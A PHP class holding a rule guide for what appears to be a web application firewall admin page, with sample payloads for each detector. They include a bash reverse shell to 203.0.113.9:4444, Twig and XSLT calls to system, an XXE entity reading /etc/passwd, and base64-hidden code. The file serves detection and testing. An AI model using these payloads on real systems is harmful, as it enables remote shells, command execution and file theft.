<?php

declare(strict_types=1);

// Admin rule guide: each entry is display text and example payload data that
// the test suite asserts triggers its detector. Nothing here is executed.
final class RuleGuide
{
    private const CATEGORIES = [
        'sqli' => ['The attacker slips SQL into a value.', 'Technical content that quotes SQL.'],
        'xss' => ['The attacker submits HTML or JavaScript.', 'Rich-text editors and HTML templates.'],
        'rce' => ['The attacker adds shell syntax to a value.', 'Technical content that quotes commands.'],
        'ssti' => ['The attacker sends template syntax.', 'Document templates with placeholders.'],
        'xxe' => ['The attacker sends an XML document whose declarations read files.', 'XML imports that declare an XML DTD.'],
    ];

    private const RULES = [
        'CMD-004' => ['A command that connects the server back to the attacker.', 'bash -i >& /dev/tcp/203.0.113.9/4444 0>&1', 'Giving the attacker an interactive terminal on the server.'],
        'SSTI-006' => ['A Twig filter that calls a system function.', "{{['id']|filter('system')}}", 'Running commands on a PHP server that uses Twig.'],
        'XXE-001' => ['An entity whose content comes from a file or a URL.', '<!ENTITY x SYSTEM "file:///etc/passwd">', 'Reading server files or calling internal services.'],
        'XXE-007' => ['Declarations inside the document type.', '<!DOCTYPE a [<!ELEMENT a ANY>]>', 'Preparing an entity attack.'],
        'XXE-006' => ['An XSLT stylesheet that calls dangerous functions.', '<xsl:value-of select="php:function(\'system\',\'id\')"/>', 'Reading files or running commands during a transformation.'],
        'PHP-005' => ['A function used to decode hidden code.', 'base64_decode("ZXZhbA==")', 'Hiding malicious code from protections and from code review.'],
    ];
}
